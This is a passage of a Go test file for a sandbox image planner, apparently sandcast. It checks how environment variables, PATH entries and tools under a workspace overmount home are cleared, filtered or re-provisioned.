	m.Targets = manifest.Targets{Container: &manifest.Target{Image: "localhost/demo"}}
	cin := testInputs(t, m, nil)
	cin.Target = manifest.TargetContainer
	cin.Probe.Facts.Path = in.Probe.Facts.Path
	cp, err := Build(cin)
	require.NoError(t, err)
	assert.NotContains(t, strings.Join(cp.Notices, "\n"), "is left out of the image PATH", "no overmount on the container target")
	for _, e := range cp.Image.Env {
		assert.NotEqual(t, "PATH", e.Name, "the container target keeps the base image's PATH")
	}
}

// TestBuildClearsBaseEnvUnderOvermount covers #18: a base image variable
// that names only paths under the overmount home is set to the empty value
// in the image environment and unset by the session script; a colon list
// keeps its other entries; HOME, variables outside the home and variables a
// component sets stay; the container target changes nothing.
func TestBuildClearsBaseEnvUnderOvermount(t *testing.T) {
	baseEnv := []probe.EnvVar{
		{Name: "HOME", Value: "/sandbox"},
		{Name: "PYTHONPATH", Value: "/sandbox/lib:/usr/lib/extra"},
		{Name: "UV_PYTHON_INSTALL_DIR", Value: "/sandbox/.uv/python"},
		{Name: "VIRTUAL_ENV", Value: "/sandbox/.venv"},
		{Name: "JAVA_HOME", Value: "/usr/lib/jvm/default"},
		{Name: "GOPATH", Value: "/sandbox/go"},
		{Name: "SANDBOXED", Value: "/sandboxed/x"},
	}
	in := testInputs(t, testManifest(), nil)
	in.Probe.Facts.Env = baseEnv
	p, err := Build(in)
	require.NoError(t, err)
	env := envMap(p.Image.Env)
	assert.Equal(t, []string{"VIRTUAL_ENV"}, p.Image.Cleared)
	assert.Equal(t, UVPythonDir, env[UVPythonDirVar], "replaced, not cleared (spec 004 FR-020)")
	for _, name := range p.Image.Cleared {
		v, ok := env[name]
		assert.True(t, ok, name)
		assert.Empty(t, v, name)
	}
	assert.Equal(t, "/usr/lib/extra", env["PYTHONPATH"])
	assert.Equal(t, "/opt/go", env["GOPATH"], "the go component's GOPATH wins")
	for _, name := range []string{"HOME", "JAVA_HOME", "SANDBOXED"} {
		assert.NotContains(t, env, name)
	}
	notices := strings.Join(p.Notices, "\n")
	assert.Contains(t, p.Notices, "workspace-path: image: base image variable VIRTUAL_ENV=/sandbox/.venv points under the overmount home /sandbox and is cleared in the image environment and unset in sessions; a tool that reads it would use the mounted workspace")
	assert.Contains(t, p.Notices, "workspace-path: image: base image variable PYTHONPATH=/sandbox/lib:/usr/lib/extra names entries under the overmount home /sandbox; the image environment and sessions keep /usr/lib/extra")
	assert.Contains(t, notices, "UV_PYTHON_INSTALL_DIR=/sandbox/.uv/python points under")
	assert.NotContains(t, notices, "GOPATH=/sandbox/go")
	assert.NotContains(t, notices, "HOME=/sandbox")

	script := SessionEnvScriptFor(p)
	assert.Contains(t, script, "\tunset VIRTUAL_ENV\n")
	assert.NotContains(t, script, "export VIRTUAL_ENV")
	assert.Contains(t, script, "export PYTHONPATH='/usr/lib/extra'")

	m := testManifest()
	m.Targets = manifest.Targets{Container: &manifest.Target{Image: "localhost/demo"}}
	cin := testInputs(t, m, nil)
	cin.Target = manifest.TargetContainer
	cin.Probe.Facts.Env = baseEnv
	cp, err := Build(cin)
	require.NoError(t, err)
	assert.Empty(t, cp.Image.Cleared)
	assert.NotContains(t, envMap(cp.Image.Env), "VIRTUAL_ENV")
	assert.NotContains(t, strings.Join(cp.Notices, "\n"), "base image variable")
	assert.NotContains(t, SessionEnvScriptFor(cp), "unset VIRTUAL_ENV")
}

// TestBuildClearsBaseEnvEdges pins the edges of the #18 rule: a cleared
// BASH_ENV or ENV is not a plan error (it names no file), and a relative one
// is cleared; a URI is judged as a whole; LD_LIBRARY_PATH also splits on ';'; a loader search
// path drops its empty and relative entries, which resolve from the working
// directory, the mounted workspace, while other variables keep them (an
// empty MANPATH entry is the system default, a URL splits into relative
// parts); an entry that only
// path.Clean moves outside the home is kept; mise's own variables keep the
// mise value; Cleared is sorted whatever order the probe gave.
func TestBuildClearsBaseEnvEdges(t *testing.T) {
	in := testInputs(t, testManifest(), nil)
	in.Probe.Facts.Env = []probe.EnvVar{
		{Name: "VIRTUAL_ENV", Value: "/sandbox/.venv::"},
		{Name: "BASH_ENV", Value: "/sandbox/.bash_env"},
		{Name: "ENV", Value: ".shrc"},
		{Name: "ZDOTDIR", Value: "/sandbox/.zsh"},
		{Name: "LD_LIBRARY_PATH", Value: "/sandbox/lib::/usr/lib;lib"},
		{Name: "PYTHONPATH", Value: "/sandbox/lib:src:/opt/py"},
		{Name: "CLEANED", Value: "/sandbox/../usr/lib:/sandbox/x"},
		{Name: "MIRROR", Value: "https://mirror/simple"},
		{Name: "DATABASE_URL", Value: "sqlite:/sandbox/app.db"},
		{Name: "CACHE_URL", Value: "file:///sandbox/.cache"},
		{Name: "LD_LIBRARY_PATH_X", Value: "/opt/lib;/sandbox/lib"},
		{Name: "PERL5LIB", Value: "/opt/perl;lib"},
		{Name: "SRC_LIST", Value: "/sandbox/lib:src"},
		{Name: "MANPATH", Value: ":/sandbox/.local/share/man:/opt/man"},
		{Name: "NODE_PATH", Value: "/usr/lib/node_modules:"},
		{Name: "OTHER_LIST", Value: "src:/opt/x"},
		{Name: "RUBYLIB", Value: "lib"},
		{Name: "MISE_DATA_DIR", Value: "/sandbox/.mise"},
	}
	p, err := Build(in)
	require.NoError(t, err, "a cleared startup variable does not fail the overmount guard")
	assert.Equal(t, []string{"BASH_ENV", "CACHE_URL", "DATABASE_URL", "ENV", "RUBYLIB", "VIRTUAL_ENV"}, p.Image.Cleared)
	assert.Equal(t, "/opt/sandcast/zdotdir", envMap(p.Image.Env)["ZDOTDIR"], "the zsh relocation sets ZDOTDIR, so the base value is not cleared")
	env := envMap(p.Image.Env)
	for _, name := range p.Image.Cleared {
		assert.Empty(t, env[name], name)
	}
	assert.Equal(t, "/usr/lib", env["LD_LIBRARY_PATH"], "the empty and the ';'-separated relative entry would be the working directory")
	assert.Equal(t, "/opt/py", env["PYTHONPATH"], "the relative entry would resolve in the workspace")
	assert.Equal(t, "/sandbox/../usr/lib", env["CLEANED"], "an entry that resolves outside the home is kept as written")
	assert.NotContains(t, env, "MIRROR", "a URL outside the home is left as it is")
	assert.NotContains(t, env, "LD_LIBRARY_PATH_X", "only LD_LIBRARY_PATH splits on ';'")
	assert.NotContains(t, env, "PERL5LIB", "PERL5LIB has one absolute entry: only LD_LIBRARY_PATH splits on ';'")
	assert.Equal(t, "src", env["SRC_LIST"], "only loader search paths drop relative entries")
	assert.Equal(t, ":/opt/man", env["MANPATH"], "an empty MANPATH entry stands for the system default")
	assert.Equal(t, "/usr/lib/node_modules", env["NODE_PATH"], "a loader path drops its empty entry without any entry under the home")
	assert.NotContains(t, env, "OTHER_LIST", "another variable without an entry under the home is left as it is")
	assert.Contains(t, p.Notices, "workspace-path: image: base image variable NODE_PATH=/usr/lib/node_modules: has entries that are not absolute, which resolve in the mounted workspace; the image environment and sessions keep /usr/lib/node_modules")
	assert.NotContains(t, env, "MISE_DATA_DIR", "mise's own variables are set by the mise layer, never cleared here")
	assert.Contains(t, p.Notices, "workspace-path: image: base image variable LD_LIBRARY_PATH=/sandbox/lib::/usr/lib;lib names entries under the overmount home /sandbox; the image environment and sessions keep /usr/lib (the entries that are not absolute are dropped as well)")
	assert.Contains(t, p.Notices, "workspace-path: image: base image variable ENV=.shrc is not a plain absolute path, so a shell could read its startup file from the mounted workspace, and is cleared in the image environment and unset in sessions; a tool that reads it would use the mounted workspace")
	assert.Contains(t, p.Notices, "workspace-path: image: base image variable DATABASE_URL=sqlite:/sandbox/app.db points under the overmount home /sandbox and is cleared in the image environment and unset in sessions; a tool that reads it would use the mounted workspace")
	assert.NotContains(t, strings.Join(p.Notices, "\n"), "MISE_DATA_DIR")
	assert.Contains(t, p.Notices, "workspace-path: image: base image variable RUBYLIB=lib has only entries that are not absolute, which resolve in the mounted workspace, and is cleared in the image environment and unset in sessions; a tool that reads it would use the mounted workspace")
	assert.Contains(t, SessionEnvScriptFor(p), "\tunset BASH_ENV CACHE_URL DATABASE_URL ENV RUBYLIB VIRTUAL_ENV\n")
}

// TestSetImagePath pins the image PATH rule: nothing without an overmount
// home or when no base PATH directory lies under it (the image keeps the
// base image's PATH); otherwise the base PATH without those directories, in
// order and without duplicates, the OpenShell default PATH when nothing is
// left, and a component or harness PATH replaced with a notice.
func TestSetImagePath(t *testing.T) {
	set := func(setup *ImageSetup, basePath []string, overmount string) (notices, hidden []string) {
		t.Helper()
		return setImagePath(setup, basePath, overmount)
	}
	setup := ImageSetup{Env: []EnvVar{{Name: "GOPATH", Value: "/opt/go"}}}
	notices, hidden := set(&setup, []string{"/sandbox/.venv/bin", ".", "/usr/bin"}, "")
	assert.Empty(t, notices)
	assert.Empty(t, hidden)
	assert.Equal(t, []EnvVar{{Name: "GOPATH", Value: "/opt/go"}}, setup.Env, "no overmount home: untouched")
	notices, hidden = set(&setup, []string{"/usr/local/bin", "/usr/bin", "/bin"}, "/sandbox")
	assert.Empty(t, notices)
	assert.Empty(t, hidden)
	assert.Equal(t, []EnvVar{{Name: "GOPATH", Value: "/opt/go"}}, setup.Env, "a clean base PATH: untouched")

	// Entries under the overmount home and entries that are not absolute
	// (relative, tilde, empty) go; the rest keeps its order, once each.
	notices, hidden = set(&setup, []string{"/sandbox/.venv/bin", "~/.local/bin", "/usr/local/bin", ".", "/usr/bin/", "", "bin", "/usr/local/bin", "/sandbox", "/bin", "/sandboxes/bin"}, "/sandbox")
	assert.Empty(t, notices, "a base image PATH is rewritten without a notice; the plan reports the hidden entries")
	assert.Equal(t, []string{"/sandbox/.venv/bin", "~/.local/bin", ".", "bin", "/sandbox"}, hidden)
	assert.Equal(t, []EnvVar{{Name: "GOPATH", Value: "/opt/go"}, {Name: "PATH", Value: "/usr/local/bin:/usr/bin:/bin:/sandboxes/bin"}}, setup.Env)

	setup = ImageSetup{}
	_, hidden = set(&setup, []string{"/sandbox/.venv/bin", "/sandbox/bin"}, "/sandbox")
	assert.Equal(t, []string{"/sandbox/.venv/bin", "/sandbox/bin"}, hidden)
	assert.Equal(t, []EnvVar{{Name: "PATH", Value: strings.Join(OpenShellDefaultPath, ":")}}, setup.Env, "nothing left: the OpenShell default PATH")

	// A component or harness PATH is the PATH the image ends up with: its
	// $PATH entry stands for the base image's PATH, its own directories
	// outside the home are kept, and the change is reported.
	setup = ImageSetup{Env: []EnvVar{{Name: "PATH", Value: "/opt/tool/bin:$PATH"}}}
	notices, hidden = set(&setup, []string{"/sandbox/.venv/bin", "/usr/bin", "/bin"}, "/sandbox")
	assert.Equal(t, []string{"component or harness env PATH=/opt/tool/bin:$PATH is replaced by the image PATH /opt/tool/bin:/usr/bin:/bin, which leaves out the entries under the overmount home /sandbox and the entries that are not absolute"}, notices)
	assert.Equal(t, []string{"/sandbox/.venv/bin"}, hidden)
	assert.Equal(t, []EnvVar{{Name: "PATH", Value: "/opt/tool/bin:/usr/bin:/bin"}}, setup.Env)
	// A component PATH that names the home on a clean base is filtered too.
	setup = ImageSetup{Env: []EnvVar{{Name: "PATH", Value: "/sandbox/.local/bin:${PATH}"}}}
	notices, hidden = set(&setup, []string{"/usr/bin", "/bin"}, "/sandbox")
	assert.Len(t, notices, 1)
	assert.Equal(t, []string{"/sandbox/.local/bin"}, hidden)
	assert.Equal(t, []EnvVar{{Name: "PATH", Value: "/usr/bin:/bin"}}, setup.Env)
	// With nothing to leave out, only $PATH is replaced, as ENV quotes it.
	setup = ImageSetup{Env: []EnvVar{{Name: "PATH", Value: "/opt/tool/bin:$PATH"}}}
	notices, hidden = set(&setup, []string{"/usr/bin", "/bin"}, "/sandbox")
	assert.Empty(t, notices)
	assert.Empty(t, hidden)
	assert.Equal(t, []EnvVar{{Name: "PATH", Value: "/opt/tool/bin:/usr/bin:/bin"}}, setup.Env)
	// A clean component PATH on a dirty base stays as it is: it never
	// included the base image's entries.
	setup = ImageSetup{Env: []EnvVar{{Name: "PATH", Value: "/opt/tool/bin:/usr/bin:/bin"}}}
	notices, hidden = set(&setup, []string{"/sandbox/.venv/bin", "/usr/bin", "/bin"}, "/sandbox")
	assert.Empty(t, notices)
	assert.Empty(t, hidden)
	assert.Equal(t, []EnvVar{{Name: "PATH", Value: "/opt/tool/bin:/usr/bin:/bin"}}, setup.Env)

	assert.Equal(t, "base image PATH entry . is not absolute and would resolve from the working directory or the home, the mounted workspace in a session; it is left out of the image PATH and the session PATH", hiddenPathReason(".", "/sandbox"))
	assert.Contains(t, hiddenPathReason("/sandbox/.venv/bin", "/sandbox"), "base image PATH directory /sandbox/.venv/bin lies under the overmount home /sandbox and is left out of the image PATH and the session PATH")
}

// TestBuildRefusesSessionPathMarker: the once-per-session marker of the
// session environment script must never be part of the image environment,
// or the default agent's session would skip the strip of the inherited
// PATH; a component that sets it fails the plan on the OpenShell target.
func TestBuildRefusesSessionPathMarker(t *testing.T) {
	in := testInputs(t, testManifest(), nil)
	for _, w := range in.Wanted {
		if w.Key == "go" {
			w.Def.Image.Env[SessionPathMarker] = "1"
		}
	}
	_, err := Build(in)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "image env SANDCAST_PATH_STRIPPED is reserved")
}

// TestBuildWorkspaceRuleMixedAndMultiHit covers the workspace rule at the
// plan level (D6 of the reconciliation): a tool with hits under and outside
// the overmount home is shadowed with the workspace-path and unknown-version
// notices and no relocation notice, and a tool whose every hit lies under
// the home is re-provisioned with a relocation notice that names them all.
func TestBuildWorkspaceRuleMixedAndMultiHit(t *testing.T) {
	in := testInputs(t, testManifest(), nil)
	in.Probe.Checks["go"] = probe.CheckResult{ComponentKey: "go", Status: probe.StatusPresent, Version: "1.25.0", Path: "/sandbox/go/bin/go", Bins: []probe.BinHits{{Name: "go", Paths: []string{"/sandbox/go/bin/go", "/usr/local/go/bin/go"}}}}
	p, err := Build(in)
	require.NoError(t, err)
	assert.Equal(t, ActionShadow, p.Component("go").Action)
	for _, r := range p.Relocations {
		assert.NotEqual(t, NoticeReprovisioned, r.Kind, "a mixed tool is not re-provisioned: %+v", r)
	}
	joined := strings.Join(p.Notices, "\n")
	assert.Contains(t, joined, "workspace-path: go: first PATH hit /sandbox/go/bin/go lies under the overmount home /sandbox and is ignored; /usr/local/go/bin/go decides")
	assert.Contains(t, joined, "unknown-version: go: the probed version came from the ignored copy under the overmount home; installing locked")

	in = testInputs(t, testManifest(), nil)
	in.Probe.Checks["go"] = probe.CheckResult{ComponentKey: "go", Status: probe.StatusPresent, Version: "1.25.0", Path: "/sandbox/go/bin/go", Bins: []probe.BinHits{{Name: "go", Paths: []string{"/sandbox/go/bin/go", "/sandbox/.local/bin/go"}}}}
	p, err = Build(in)
	require.NoError(t, err)
	assert.Equal(t, ActionInstall, p.Component("go").Action)
	var found bool
	for _, r := range p.Relocations {
		if r.Kind == NoticeReprovisioned && r.Subject == "go" {
			found = true
			assert.Equal(t, "/sandbox/go/bin/go, /sandbox/.local/bin/go", r.From, "every hidden hit is named")
			assert.Equal(t, MiseDataDir, r.To)
		}
	}
	assert.True(t, found, "a tool hidden at every hit is re-provisioned: %v", p.Relocations)
	assert.NotContains(t, strings.Join(p.Notices, "\n"), "workspace-path: go:")
}

// TestBuildHiddenToolUnresolvedOrFragment checks what the plan reports for
// a hidden tool that no definition can install: it is unresolved, and the
// relocation notice has the hidden kind, no destination, and says so
// (contracts/relocation-notice.md); with a stored fragment the tool is
// re-provisioned and the destination is the fragment's /opt tree.
func TestBuildHiddenToolUnresolvedOrFragment(t *testing.T) {
	m := testManifest()
	m.Components = append(m.Components, manifest.ComponentRef{Key: "git"})
	in := testInputs(t, m, nil)
	in.Probe.Facts.PackageManager = PackageManagerNone
	in.Probe.Checks["git"] = probe.CheckResult{ComponentKey: "git", Status: probe.StatusPresent, Version: "2.43.0", Path: "/sandbox/bin/git", Bins: []probe.BinHits{{Name: "git", Paths: []string{"/sandbox/bin/git"}}}}
	p, err := Build(in)
	require.NoError(t, err)
	require.True(t, slices.ContainsFunc(p.Unresolved, func(u Unresolved) bool { return u.Key == "git" }), "git is unresolved: %+v", p.Unresolved)
	assert.Contains(t, p.Notices, "component git was found only under /sandbox/bin/git (hidden once the workspace is mounted over the home); no definition or fragment can provision it, so it is unresolved")
	i := slices.IndexFunc(p.Relocations, func(r RelocationNotice) bool { return r.Subject == "git" })
	require.GreaterOrEqual(t, i, 0, "a relocation notice for git: %+v", p.Relocations)
	assert.Equal(t, RelocationNotice{Kind: NoticeHidden, Subject: "git", From: "/sandbox/bin/git"}, p.Relocations[i], "the hidden kind, without a destination")

	in = testInputs(t, m, map[string]StoredFragment{"git": {Key: "git", Source: ".sandcast/fragments/git.containerfile", Body: "USER root\nRUN echo git\n"}})
	in.Probe.Facts.PackageManager = PackageManagerNone
	in.Probe.Checks["git"] = probe.CheckResult{ComponentKey: "git", Status: probe.StatusPresent, Version: "2.43.0", Path: "/sandbox/bin/git", Bins: []probe.BinHits{{Name: "git", Paths: []string{"/sandbox/bin/git"}}}}
	p, err = Build(in)
	require.NoError(t, err)
	assert.Contains(t, p.Notices, "component git was found only under /sandbox/bin/git (hidden once the workspace is mounted over the home); it is provisioned to /opt/git instead")
	i = slices.IndexFunc(p.Relocations, func(r RelocationNotice) bool { return r.Subject == "git" })
	require.GreaterOrEqual(t, i, 0)
	assert.Equal(t, RelocationNotice{Kind: NoticeReprovisioned, Subject: "git", From: "/sandbox/bin/git", To: "/opt/git"}, p.Relocations[i])
}
